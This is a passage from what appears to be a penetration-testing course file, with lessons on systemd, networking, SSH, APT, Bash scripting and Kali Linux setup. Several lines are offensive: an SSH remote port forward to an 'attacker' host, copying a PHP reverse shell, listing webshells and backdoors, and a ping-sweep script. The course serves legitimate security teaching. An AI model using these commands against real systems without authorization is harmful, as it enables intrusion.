    <tr><td><code>SIGCONT</code></td><td>18</td><td>Resume paused process</td></tr>
    <tr><td><code>SIGHUP</code></td><td>1</td><td>Hang up / reload configuration</td></tr>
    <tr><td><code>SIGINT</code></td><td>2</td><td>Interrupt (Ctrl+C)</td></tr>
  </tbody>
</table>
`
      },
      {
        id: 'l6-2',
        title: 'Systemd & Service Management',
        duration: '12 min',
        difficulty: 'Intermediate',
        content: `
<h2>What is Systemd?</h2>
<p><code>systemd</code> is the init system and service manager used by most modern Linux distributions including Kali Linux, Ubuntu, and Fedora. It manages system services (daemons), boot processes, and system state.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Start a service</span>
<span class="command">sudo systemctl start apache2</span>

<span class="comment"># Stop a service</span>
<span class="command">sudo systemctl stop apache2</span>

<span class="comment"># Restart a service</span>
<span class="command">sudo systemctl restart apache2</span>

<span class="comment"># Reload configuration without restart</span>
<span class="command">sudo systemctl reload apache2</span>

<span class="comment"># Check service status</span>
<span class="command">sudo systemctl status apache2</span>

<span class="comment"># Enable service to start on boot</span>
<span class="command">sudo systemctl enable apache2</span>

<span class="comment"># Disable service from starting on boot</span>
<span class="command">sudo systemctl disable apache2</span>

<span class="comment"># Check if a service is active</span>
<span class="command">systemctl is-active apache2</span>

<span class="comment"># List all running services</span>
<span class="command">systemctl list-units --type=service --state=running</span>

<span class="comment"># List all enabled services</span>
<span class="command">systemctl list-unit-files --type=service --state=enabled</span>

<span class="comment"># View service logs</span>
<span class="command">journalctl -u apache2</span>

<span class="comment"># View logs in real-time</span>
<span class="command">journalctl -u apache2 -f</span>

<span class="comment"># View boot logs</span>
<span class="command">journalctl -b</span></pre></div></div>

<h2>Common Services for Hackers</h2>
<table class="command-table">
  <thead><tr><th>Service</th><th>Purpose</th><th>Default Port</th></tr></thead>
  <tbody>
    <tr><td><code>apache2</code></td><td>Web server for hosting payloads</td><td>80</td></tr>
    <tr><td><code>ssh</code></td><td>Remote access to machines</td><td>22</td></tr>
    <tr><td><code>postgresql</code></td><td>Database for Metasploit</td><td>5432</td></tr>
    <tr><td><code>mysql</code></td><td>Database server</td><td>3306</td></tr>
    <tr><td><code>tor</code></td><td>Anonymous networking</td><td>9050</td></tr>
    <tr><td><code>openvpn</code></td><td>VPN connections (e.g., HackTheBox)</td><td>1194</td></tr>
  </tbody>
</table>

<div class="info-box tip">
  <span class="icon">💡</span>
  <div class="content">
    <div class="title">Pro Tip</div>
    <div class="text">Before using Metasploit, always start the PostgreSQL database: <code>sudo systemctl start postgresql</code>. Then initialize the database with <code>sudo msfdb init</code>.</div>
  </div>
</div>
`
      }
    ]
  },

  // ─── MODULE 7 ────────────────────────────────────────
  {
    id: 'm7',
    number: 7,
    title: 'Networking in Linux',
    desc: 'Configure networks, analyze traffic, and master essential networking commands.',
    icon: '🌐',
    lessons: [
      {
        id: 'l7-1',
        title: 'Network Configuration & Tools',
        duration: '16 min',
        difficulty: 'Intermediate',
        content: `
<h2>Network Configuration Commands</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># View network interfaces and IP addresses</span>
<span class="command">ip addr show</span>
<span class="command">ip a</span>                         <span class="comment"># Short form</span>

<span class="comment"># Legacy command (still widely used)</span>
<span class="command">ifconfig</span>

<span class="comment"># View only IPv4 addresses</span>
<span class="command">ip -4 addr</span>

<span class="comment"># View routing table</span>
<span class="command">ip route show</span>
<span class="command">route -n</span>

<span class="comment"># View default gateway</span>
<span class="command">ip route | grep default</span>

<span class="comment"># View DNS servers</span>
<span class="command">cat /etc/resolv.conf</span>

<span class="comment"># View network connections</span>
<span class="command">ss -tulanp</span>
<span class="comment"># t=TCP, u=UDP, l=listening, a=all, n=numeric, p=process</span>

<span class="comment"># Legacy: netstat</span>
<span class="command">netstat -tulanp</span>

<span class="comment"># View ARP table</span>
<span class="command">arp -a</span>
<span class="command">ip neigh</span>

<span class="comment"># View hostname</span>
<span class="command">hostname</span>
<span class="command">hostname -I</span>               <span class="comment"># Show all IP addresses</span>

<span class="comment"># View network statistics</span>
<span class="command">ip -s link</span></pre></div></div>

<h2>Network Diagnostic Commands</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Test connectivity</span>
<span class="command">ping -c 4 google.com</span>

<span class="comment"># Trace route to destination</span>
<span class="command">traceroute google.com</span>

<span class="comment"># DNS lookup</span>
<span class="command">nslookup google.com</span>
<span class="command">dig google.com</span>
<span class="command">dig google.com MX</span>          <span class="comment"># Mail servers</span>
<span class="command">dig google.com NS</span>          <span class="comment"># Name servers</span>
<span class="command">dig google.com ANY</span>         <span class="comment"># All records</span>

<span class="comment"># Reverse DNS lookup</span>
<span class="command">dig -x 8.8.8.8</span>

<span class="comment"># WHOIS lookup (domain registration info)</span>
<span class="command">whois example.com</span>

<span class="comment"># Download files from the web</span>
<span class="command">wget https://example.com/file.zip</span>
<span class="command">curl -O https://example.com/file.zip</span>

<span class="comment"># View HTTP headers</span>
<span class="command">curl -I https://example.com</span>

<span class="comment"># Transfer data with curl</span>
<span class="command">curl -X POST -d "user=admin&pass=test" https://target.com/login</span></pre></div></div>

<h2>Network Configuration Files</h2>
<table class="command-table">
  <thead><tr><th>File</th><th>Purpose</th></tr></thead>
  <tbody>
    <tr><td><code>/etc/hostname</code></td><td>System hostname</td></tr>
    <tr><td><code>/etc/hosts</code></td><td>Static hostname-to-IP mappings</td></tr>
    <tr><td><code>/etc/resolv.conf</code></td><td>DNS server configuration</td></tr>
    <tr><td><code>/etc/network/interfaces</code></td><td>Network interface configuration (Debian)</td></tr>
    <tr><td><code>/etc/NetworkManager/</code></td><td>NetworkManager configuration directory</td></tr>
  </tbody>
</table>

<div class="info-box tip">
  <span class="icon">💡</span>
  <div class="content">
    <div class="title">Hacker Tip</div>
    <div class="text">Edit <code>/etc/hosts</code> to map custom domain names to IP addresses. This is useful in CTF challenges and HackTheBox machines: <code>echo "10.10.10.1 target.htb" | sudo tee -a /etc/hosts</code></div>
  </div>
</div>
`
      },
      {
        id: 'l7-2',
        title: 'SSH & Remote Access',
        duration: '14 min',
        difficulty: 'Intermediate',
        content: `
<h2>SSH — Secure Shell</h2>
<p>SSH is the primary protocol for secure remote access to Linux systems. It encrypts all traffic and supports password and key-based authentication.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Connect to a remote server</span>
<span class="command">ssh user@192.168.1.100</span>

<span class="comment"># Connect on a custom port</span>
<span class="command">ssh -p 2222 user@target.com</span>

<span class="comment"># Generate SSH key pair</span>
<span class="command">ssh-keygen -t rsa -b 4096</span>
<span class="command">ssh-keygen -t ed25519</span>         <span class="comment"># Newer, more secure</span>

<span class="comment"># Copy your public key to a remote server</span>
<span class="command">ssh-copy-id user@192.168.1.100</span>

<span class="comment"># Transfer files securely (SCP)</span>
<span class="command">scp file.txt user@remote:/home/user/</span>
<span class="command">scp user@remote:/var/log/auth.log ./</span>
<span class="command">scp -r folder/ user@remote:/backup/</span>

<span class="comment"># SFTP — Interactive file transfer</span>
<span class="command">sftp user@remote</span>

<span class="comment"># SSH Tunneling (Local Port Forward)</span>
<span class="command">ssh -L 8080:localhost:80 user@remote</span>
<span class="comment"># Access remote port 80 through local port 8080</span>

<span class="comment"># Dynamic SOCKS proxy through SSH</span>
<span class="command">ssh -D 9050 user@remote</span>
<span class="comment"># Route browser traffic through the remote server</span>

<span class="comment"># Remote Port Forwarding</span>
<span class="command">ssh -R 4444:localhost:22 user@attacker</span>
<span class="comment"># Expose local port 22 on remote machine's port 4444</span>

<span class="comment"># Execute a command on remote server without shell</span>
<span class="command">ssh user@remote 'ls -la /var/log'</span>

<span class="comment"># Start SSH service on Kali</span>
<span class="command">sudo systemctl start ssh</span>
<span class="command">sudo systemctl enable ssh</span></pre></div></div>

<h2>SSH Security Best Practices</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Edit SSH server configuration</span>
<span class="command">sudo nano /etc/ssh/sshd_config</span>

<span class="comment"># Recommended security settings:</span>
<span class="output">PermitRootLogin no              # Disable root login</span>
<span class="output">PasswordAuthentication no       # Use key-based auth only</span>
<span class="output">Port 2222                       # Change default port</span>
<span class="output">MaxAuthTries 3                  # Limit login attempts</span>
<span class="output">AllowUsers kali                 # Whitelist users</span>

<span class="comment"># After changes, restart SSH</span>
<span class="command">sudo systemctl restart ssh</span>

<span class="comment"># Set correct permissions on SSH keys</span>
<span class="command">chmod 700 ~/.ssh</span>
<span class="command">chmod 600 ~/.ssh/id_rsa</span>
<span class="command">chmod 644 ~/.ssh/id_rsa.pub</span>
<span class="command">chmod 600 ~/.ssh/authorized_keys</span></pre></div></div>
`
      }
    ]
  },

  // ─── MODULE 8 ────────────────────────────────────────
  {
    id: 'm8',
    number: 8,
    title: 'Package Management',
    desc: 'Install, update, and manage software packages on Debian/Ubuntu/Kali systems.',
    icon: '📦',
    lessons: [
      {
        id: 'l8-1',
        title: 'APT Package Manager',
        duration: '12 min',
        difficulty: 'Beginner',
        content: `
<h2>APT — Advanced Package Tool</h2>
<p>APT is the package management system used by Debian-based distributions including Kali Linux, Ubuntu, and Linux Mint. It handles downloading, installing, updating, and removing software packages.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Update the package list (always do this first!)</span>
<span class="command">sudo apt update</span>

<span class="comment"># Upgrade all installed packages</span>
<span class="command">sudo apt upgrade -y</span>

<span class="comment"># Full upgrade (handles dependency changes)</span>
<span class="command">sudo apt full-upgrade -y</span>

<span class="comment"># Install a package</span>
<span class="command">sudo apt install nmap</span>

<span class="comment"># Install multiple packages</span>
<span class="command">sudo apt install nmap wireshark burpsuite -y</span>

<span class="comment"># Remove a package</span>
<span class="command">sudo apt remove firefox</span>

<span class="comment"># Remove package + configuration files</span>
<span class="command">sudo apt purge firefox</span>

<span class="comment"># Remove unused dependencies</span>
<span class="command">sudo apt autoremove -y</span>

<span class="comment"># Search for a package</span>
<span class="command">apt search nmap</span>

<span class="comment"># Show package information</span>
<span class="command">apt show nmap</span>

<span class="comment"># List installed packages</span>
<span class="command">apt list --installed</span>

<span class="comment"># List upgradable packages</span>
<span class="command">apt list --upgradable</span>

<span class="comment"># Clean package cache</span>
<span class="command">sudo apt clean</span>
<span class="command">sudo apt autoclean</span>

<span class="comment"># Fix broken dependencies</span>
<span class="command">sudo apt --fix-broken install</span>

<span class="comment"># Download a .deb package without installing</span>
<span class="command">apt download nmap</span></pre></div></div>

<h2>DPKG — Low-Level Package Manager</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Install a .deb file</span>
<span class="command">sudo dpkg -i package.deb</span>

<span class="comment"># Fix dependencies after dpkg install</span>
<span class="command">sudo apt --fix-broken install</span>

<span class="comment"># Remove a package</span>
<span class="command">sudo dpkg -r package-name</span>

<span class="comment"># List all installed packages</span>
<span class="command">dpkg -l</span>

<span class="comment"># Check if a specific package is installed</span>
<span class="command">dpkg -l | grep nmap</span>

<span class="comment"># List files installed by a package</span>
<span class="command">dpkg -L nmap</span>

<span class="comment"># Find which package owns a file</span>
<span class="command">dpkg -S /usr/bin/nmap</span></pre></div></div>

<h2>Managing Repositories</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># View configured repositories</span>
<span class="command">cat /etc/apt/sources.list</span>

<span class="comment"># Add a PPA (Ubuntu)</span>
<span class="command">sudo add-apt-repository ppa:some/ppa</span>

<span class="comment"># Kali Linux sources.list should contain:</span>
<span class="output">deb http://http.kali.org/kali kali-rolling main contrib non-free non-free-firmware</span></pre></div></div>
`
      }
    ]
  },

  // ─── MODULE 9 ────────────────────────────────────────
  {
    id: 'm9',
    number: 9,
    title: 'Shell Scripting',
    desc: 'Automate tasks with Bash scripts — from basics to advanced techniques for hackers.',
    icon: '📜',
    lessons: [
      {
        id: 'l9-1',
        title: 'Bash Scripting Fundamentals',
        duration: '18 min',
        difficulty: 'Intermediate',
        content: `
<h2>Why Learn Shell Scripting?</h2>
<p>Shell scripting allows you to automate repetitive tasks, build custom tools, and chain multiple commands together. As a hacker, you'll use scripts for reconnaissance automation, log analysis, exploit wrappers, and more.</p>

<h2>Your First Script</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment">#!/bin/bash</span>
<span class="comment"># My first bash script</span>

<span class="command">echo "Hello, Hacker!"</span>
<span class="command">echo "Current date: $(date)"</span>
<span class="command">echo "Logged in as: $(whoami)"</span>
<span class="command">echo "Working directory: $(pwd)"</span></pre></div></div>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Save, make executable, and run</span>
<span class="command">nano hello.sh</span>
<span class="command">chmod +x hello.sh</span>
<span class="command">./hello.sh</span></pre></div></div>

<h2>Variables</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment">#!/bin/bash</span>

<span class="comment"># Variable assignment (NO spaces around =)</span>
<span class="command">name="Kali"</span>
<span class="command">version=2024</span>
<span class="command">target_ip="192.168.1.100"</span>

<span class="comment"># Using variables</span>
<span class="command">echo "Welcome to $name Linux $version"</span>
<span class="command">echo "Target: $target_ip"</span>

<span class="comment"># Command substitution</span>
<span class="command">current_user=$(whoami)</span>
<span class="command">ip_address=$(hostname -I | awk '{print $1}')</span>
<span class="command">echo "User: $current_user | IP: $ip_address"</span>

<span class="comment"># Read user input</span>
<span class="command">read -p "Enter target IP: " target</span>
<span class="command">echo "Scanning $target..."</span>

<span class="comment"># Script arguments</span>
<span class="command">echo "Script name: $0"</span>
<span class="command">echo "First argument: $1"</span>
<span class="command">echo "Second argument: $2"</span>
<span class="command">echo "All arguments: $@"</span>
<span class="command">echo "Number of arguments: $#"</span></pre></div></div>

<h2>Conditionals</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment">#!/bin/bash</span>

<span class="comment"># If-else statement</span>
<span class="command">if [ "$USER" = "root" ]; then</span>
<span class="command">    echo "You are root!"</span>
<span class="command">elif [ "$USER" = "kali" ]; then</span>
<span class="command">    echo "Welcome, kali user!"</span>
<span class="command">else</span>
<span class="command">    echo "Unknown user: $USER"</span>
<span class="command">fi</span>

<span class="comment"># Check if a file exists</span>
<span class="command">if [ -f "/etc/passwd" ]; then</span>
<span class="command">    echo "File exists!"</span>
<span class="command">fi</span>

<span class="comment"># Check if a directory exists</span>
<span class="command">if [ -d "/home/kali" ]; then</span>
<span class="command">    echo "Directory exists!"</span>
<span class="command">fi</span>

<span class="comment"># Numeric comparisons</span>
<span class="command">count=5</span>
<span class="command">if [ $count -gt 3 ]; then</span>
<span class="command">    echo "Count is greater than 3"</span>
<span class="command">fi</span>
<span class="comment"># -eq (equal), -ne (not equal), -gt (greater), -lt (less)</span>
<span class="comment"># -ge (greater or equal), -le (less or equal)</span>

<span class="comment"># Check if a command succeeded</span>
<span class="command">if ping -c 1 192.168.1.1 &>/dev/null; then</span>
<span class="command">    echo "Host is up!"</span>
<span class="command">else</span>
<span class="command">    echo "Host is down!"</span>
<span class="command">fi</span></pre></div></div>

<h2>Loops</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment">#!/bin/bash</span>

<span class="comment"># For loop — iterate over list</span>
<span class="command">for port in 21 22 80 443 8080; do</span>
<span class="command">    echo "Checking port $port..."</span>
<span class="command">done</span>

<span class="comment"># For loop — range</span>
<span class="command">for i in {1..254}; do</span>
<span class="command">    ping -c 1 -W 1 192.168.1.$i &>/dev/null && echo "192.168.1.$i is UP"</span>
<span class="command">done</span>

<span class="comment"># For loop — iterate over files</span>
<span class="command">for file in /var/log/*.log; do</span>
<span class="command">    echo "Processing: $file"</span>
<span class="command">    wc -l "$file"</span>
<span class="command">done</span>

<span class="comment"># While loop</span>
<span class="command">count=1</span>
<span class="command">while [ $count -le 10 ]; do</span>
<span class="command">    echo "Attempt $count"</span>
<span class="command">    ((count++))</span>
<span class="command">done</span>

<span class="comment"># Read file line by line</span>
<span class="command">while IFS= read -r line; do</span>
<span class="command">    echo "Host: $line"</span>
<span class="command">done < hosts.txt</span></pre></div></div>

<h2>Practical Hacking Script: Ping Sweep</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment">#!/bin/bash</span>
<span class="comment"># Ping Sweep — Discover live hosts on a subnet</span>

<span class="command">if [ -z "$1" ]; then</span>
<span class="command">    echo "Usage: $0 <network-prefix>"</span>
<span class="command">    echo "Example: $0 192.168.1"</span>
<span class="command">    exit 1</span>
<span class="command">fi</span>

<span class="command">echo "[*] Scanning network: $1.0/24"</span>
<span class="command">echo "[*] Started at: $(date)"</span>
<span class="command">echo "----------------------------"</span>

<span class="command">for ip in $(seq 1 254); do</span>
<span class="command">    ping -c 1 -W 1 "$1.$ip" &>/dev/null && \</span>
<span class="command">    echo "[+] Host UP: $1.$ip" &</span>
<span class="command">done</span>
<span class="command">wait</span>

<span class="command">echo "----------------------------"</span>
<span class="command">echo "[*] Scan complete!"</span></pre></div></div>

<div class="info-box tip">
  <span class="icon">💡</span>
  <div class="content">
    <div class="title">Performance Tip</div>
    <div class="text">Notice the <code>&</code> at the end of the ping command in the script above? This runs each ping in the background, allowing all 254 pings to run concurrently instead of sequentially. The <code>wait</code> command pauses until all background jobs complete. This reduces scan time from ~4 minutes to ~1 second!</div>
  </div>
</div>
`
      }
    ]
  },

  // ─── MODULE 10 ────────────────────────────────────────
  {
    id: 'm10',
    number: 10,
    title: 'Introduction to Kali Linux',
    desc: 'Set up and explore Kali Linux — the industry standard for penetration testing.',
    icon: '🐉',
    lessons: [
      {
        id: 'l10-1',
        title: 'Kali Linux Overview & Setup',
        duration: '12 min',
        difficulty: 'Beginner',
        content: `
<h2>What is Kali Linux?</h2>
<p>Kali Linux is a Debian-based Linux distribution designed specifically for <strong>penetration testing</strong>, <strong>security auditing</strong>, and <strong>digital forensics</strong>. Developed and maintained by <strong>Offensive Security</strong>, it comes pre-loaded with over 600 security tools.</p>

<h3>Key Features</h3>
<ul>
  <li><strong>600+ Pre-installed Tools</strong> — From reconnaissance to exploitation to forensics</li>
  <li><strong>Free & Open Source</strong> — Completely free to download and use</li>
  <li><strong>Rolling Release</strong> — Continuously updated with the latest tools and patches</li>
  <li><strong>Multi-platform Support</strong> — Runs on x86, ARM, VMs, WSL, Docker, Cloud</li>
  <li><strong>Customizable</strong> — Build your own Kali ISO with live-build</li>
  <li><strong>Forensics Mode</strong> — Boot mode that doesn't touch the hard drive</li>
</ul>

<h2>Kali Linux Tool Categories</h2>
<table class="command-table">
  <thead><tr><th>Category</th><th>Description</th><th>Key Tools</th></tr></thead>
  <tbody>
    <tr><td>Information Gathering</td><td>Reconnaissance & OSINT</td><td>Nmap, Maltego, theHarvester, Recon-ng</td></tr>
    <tr><td>Vulnerability Analysis</td><td>Finding weaknesses</td><td>Nikto, OpenVAS, Nessus</td></tr>
    <tr><td>Web Application Analysis</td><td>Web app testing</td><td>Burp Suite, SQLmap, OWASP ZAP, Dirb</td></tr>
    <tr><td>Password Attacks</td><td>Cracking credentials</td><td>John the Ripper, Hashcat, Hydra</td></tr>
    <tr><td>Wireless Attacks</td><td>WiFi security testing</td><td>Aircrack-ng, Wifite, Fern WiFi</td></tr>
    <tr><td>Exploitation</td><td>Exploiting vulnerabilities</td><td>Metasploit, SearchSploit, MSFvenom</td></tr>
    <tr><td>Sniffing & Spoofing</td><td>Network traffic analysis</td><td>Wireshark, tcpdump, Ettercap</td></tr>
    <tr><td>Post-Exploitation</td><td>Maintaining access</td><td>Mimikatz, Empire, PowerSploit</td></tr>
    <tr><td>Forensics</td><td>Digital investigation</td><td>Autopsy, Volatility, Binwalk</td></tr>
    <tr><td>Reverse Engineering</td><td>Analyzing binaries</td><td>Ghidra, Radare2, GDB</td></tr>
    <tr><td>Social Engineering</td><td>Human manipulation</td><td>SET, GoPhish</td></tr>
  </tbody>
</table>

<h2>Initial Kali Setup Commands</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Update everything first</span>
<span class="command">sudo apt update && sudo apt full-upgrade -y</span>

<span class="comment"># Install all Kali tools (large download: ~15GB)</span>
<span class="command">sudo apt install kali-linux-everything -y</span>

<span class="comment"># Or install specific tool groups</span>
<span class="command">sudo apt install kali-tools-top10 -y</span>         <span class="comment"># Top 10 most popular</span>
<span class="command">sudo apt install kali-tools-web -y</span>            <span class="comment"># Web hacking tools</span>
<span class="command">sudo apt install kali-tools-exploitation -y</span>   <span class="comment"># Exploitation tools</span>
<span class="command">sudo apt install kali-tools-passwords -y</span>      <span class="comment"># Password tools</span>
<span class="command">sudo apt install kali-tools-wireless -y</span>       <span class="comment"># Wireless tools</span>
<span class="command">sudo apt install kali-tools-sniffing-spoofing -y</span>

<span class="comment"># Change default credentials</span>
<span class="command">passwd</span>

<span class="comment"># Set up the Metasploit database</span>
<span class="command">sudo systemctl start postgresql</span>
<span class="command">sudo systemctl enable postgresql</span>
<span class="command">sudo msfdb init</span>

<span class="comment"># Check Kali version</span>
<span class="command">cat /etc/os-release</span>
<span class="command">uname -a</span></pre></div></div>

<div class="info-box warning">
  <span class="icon">⚠️</span>
  <div class="content">
    <div class="title">Ethical Hacking Reminder</div>
    <div class="text">Kali Linux is a tool for <strong>authorized security testing only</strong>. Using these tools against systems without explicit permission is illegal. Always get written authorization before testing, and practice in your own lab environment using vulnerable VMs like <strong>Metasploitable</strong>, <strong>DVWA</strong>, or <strong>HackTheBox</strong>.</div>
  </div>
</div>
`
      },
      {
        id: 'l10-2',
        title: 'Kali Security Directories & Wordlists',
        duration: '15 min',
        difficulty: 'Intermediate',
        content: `
<h2>Kali Security Directory Architecture</h2>
<p>Unlike standard Linux distributions, Kali Linux organizes security tools, wordlists, payloads, and exploits into specific system directories. Knowing where these assets live will save you hours during penetration tests and CTF challenges.</p>

<h2>Essential Kali Paths & Repositories</h2>
<table class="command-table">
  <thead><tr><th>Directory Path</th><th>Description & Contents</th></tr></thead>
  <tbody>
    <tr><td><code>/usr/share/wordlists/</code></td><td>Standard wordlists for password cracking, directory fuzzing, and DNS discovery</td></tr>
    <tr><td><code>/usr/share/seclists/</code></td><td>The ultimate SecLists collection (usernames, passwords, web payloads, fuzzing)</td></tr>
    <tr><td><code>/usr/share/webshells/</code></td><td>Pre-built webshells in PHP, ASP, ASPX, JSP, Perl, Python, and CGI</td></tr>
    <tr><td><code>/usr/share/metasploit-framework/</code></td><td>Metasploit source modules, scripts, and payload generators</td></tr>
    <tr><td><code>/usr/share/exploitdb/</code></td><td>Offline Exploit Database repository (searched via <code>searchsploit</code>)</td></tr>
    <tr><td><code>/usr/share/nmap/scripts/</code></td><td>Nmap Scripting Engine (NSE) library containing 600+ detection scripts</td></tr>
    <tr><td><code>/usr/share/windows-resources/</code></td><td>Windows post-exploitation tools (Mimikatz, Sysinternals, Netcat binaries)</td></tr>
  </tbody>
</table>

<h2>Exploring Kali Wordlists & Web Shells</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># View available default wordlists</span>
<span class="command">ls -la /usr/share/wordlists/</span>

<span class="comment"># Uncompress the famous RockYou password list</span>
<span class="command">sudo gzip -d /usr/share/wordlists/rockyou.txt.gz</span>

<span class="comment"># Install SecLists (if not already installed)</span>
<span class="command">sudo apt install seclists -y</span>
<span class="command">ls -la /usr/share/seclists/</span>

<span class="comment"># Inspect available pre-built web shells</span>
<span class="command">ls -la /usr/share/webshells/</span>
<span class="command">ls -la /usr/share/webshells/php/</span>
<span class="output">php-reverse-shell.php  php-find-url.php  simple-backdoor.php</span>

<span class="comment"># Copy a PHP reverse shell to your current working directory</span>
<span class="command">cp /usr/share/webshells/php/php-reverse-shell.php ./shell.php</span>

<span class="comment"># Search for Windows binaries (e.g. mimikatz)</span>
<span class="command">ls -la /usr/share/windows-resources/mimikatz/x64/</span></pre></div></div>

<h2>Stealth & Customization: Kali Undercover</h2>
<p>Kali Linux includes a feature called <strong>Kali Undercover</strong> designed for social engineering engagements or working in public spaces where you don't want people to see you are using a security OS.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Switch desktop theme to look like Windows 10 instantly</span>
<span class="command">kali-undercover</span>

<span class="comment"># Run it again to switch back to native Kali theme</span>
<span class="command">kali-undercover</span></pre></div></div>
`
      },
      {
        id: 'l10-3',
        title: 'Terminal Productivity & Multiplexing',
        duration: '14 min',
        difficulty: 'Intermediate',
        content: `
<h2>Terminal Multiplexing for Hackers</h2>
<p>During a penetration test, you'll often run multiple listeners, web servers, scanners, and reverse shells simultaneously. Managing multiple terminal tabs or windows manually is inefficient. Terminal multiplexers allow you to manage dozens of panes and sessions inside a single window.</p>

<h2>Terminator — Multi-Pane Terminal</h2>
<p>Terminator is a feature-rich terminal emulator for Linux that supports split-screen tiling, keyboard shortcuts, and pane broadcasting.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Install Terminator</span>
<span class="command">sudo apt install terminator -y</span>

<span class="comment"># Key Terminator Shortcuts:</span>
<span class="output">Ctrl + Shift + E  → Split pane vertically (side-by-side)</span>
<span class="output">Ctrl + Shift + O  → Split pane horizontally (top-and-bottom)</span>
<span class="output">Alt  + Arrow      → Navigate between split panes</span>
<span class="output">Ctrl + Shift + W  → Close current pane</span>
<span class="output">Ctrl + Shift + T  → Open new tab</span>
<span class="output">F11               → Toggle fullscreen</span></pre></div></div>

<h2>tmux — Terminal Multiplexer</h2>
<p><code>tmux</code> runs inside any terminal and keeps sessions running in the background even if your SSH connection drops.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Start a new named tmux session</span>
<span class="command">tmux new -s hack_session</span>

<span class="comment"># Inside tmux, all shortcuts start with the prefix Ctrl+B:</span>
<span class="output">Ctrl + B, then %  → Split pane vertically</span>
<span class="output">Ctrl + B, then "  → Split pane horizontally</span>
<span class="output">Ctrl + B, then o  → Switch pane</span>
<span class="output">Ctrl + B, then d  → Detach from session (keeps processes running!)</span>

<span class="comment"># List running tmux sessions</span>
<span class="command">tmux ls</span>

<span class="comment"># Reattach to detached session</span>
<span class="command">tmux attach -t hack_session</span>

<span class="comment"># Kill session</span>
<span class="command">tmux kill-session -t hack_session</span></pre></div></div>

<h2>Hacker Aliases for .zshrc</h2>
